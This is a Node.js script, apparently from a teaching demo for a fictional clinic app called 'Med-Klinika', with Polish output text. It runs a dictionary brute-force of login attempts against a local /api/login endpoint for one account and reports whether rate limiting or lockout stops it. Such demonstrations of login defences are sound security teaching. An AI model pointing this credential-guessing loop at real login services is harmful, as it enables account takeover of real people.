#!/usr/bin/env node

const BASE_URL = process.env.BASE_URL || 'http://localhost:3000';
const TARGET_EMAIL = process.env.TARGET_EMAIL || 'jan.kowalski@medklinika.pl';

const DICTIONARY = [
  '123456',
  'haslo123',
  'qwerty',
  'medklinika',
  'admin123',
  'kowalski85',
  'zdrowie2026',
  'pacjent123', // #8 prawdziwe hasło Jana Kowalskiego
  'sekret1',
  'polska123',
  'jesien2026',
  'ostatnie99',
];

async function main() {
  console.log(`\n=== Med-Klinika: Symulator ataku Brute-Force ===`);
  console.log(`Cel: ${BASE_URL}/api/login  |  Konto: ${TARGET_EMAIL}\n`);

  const modeRes = await fetch(`${BASE_URL}/api/mode`);
  const modeData = await modeRes.json();
  const mode = modeData.mode || 'unknown';
  console.log(`Aktywny SECURITY_MODE: ${mode.toUpperCase()}\n`);

  console.log(
    `${'#'.padEnd(4)}${'Hasło'.padEnd(15)}${'HTTP'.padEnd(7)}${'Retry-After'.padEnd(13)}Komunikat`
  );
  console.log('-'.repeat(88));

  let cracked = false;

  for (let i = 0; i < DICTIONARY.length; i++) {
    const password = DICTIONARY[i];
    const res = await fetch(`${BASE_URL}/api/login`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ email: TARGET_EMAIL, password }),
    });

    const retryAfter = res.headers.get('Retry-After') || '-';
    let body = {};
    try {
      body = await res.json();
    } catch {
      // ignore non-json
    }

    const msg =
      res.status === 200
        ? `SUKCES! Zalogowano jako ${body.user?.name}`
        : body.error || body.mechanism || res.statusText;

    console.log(
      `${String(i + 1).padEnd(4)}${password.padEnd(15)}${String(res.status).padEnd(7)}${String(retryAfter).padEnd(13)}${msg}`
    );

    if (res.status === 200) {
      cracked = true;
      console.log(`\n>>> HASŁO ZŁAMANE w próbie #${i + 1}: "${password}" <<<\n`);
      break;
    }
  }

  if (!cracked) {
    console.log(
      '\n>>> ATAK ZABLOKOWANY! Nawet prawdziwe hasło (#8: pacjent123) zostało odrzucone. <<<\n'
    );
  }
}

main().catch((err) => {
  console.error('Błąd skryptu brute-force:', err);
  process.exit(1);
});
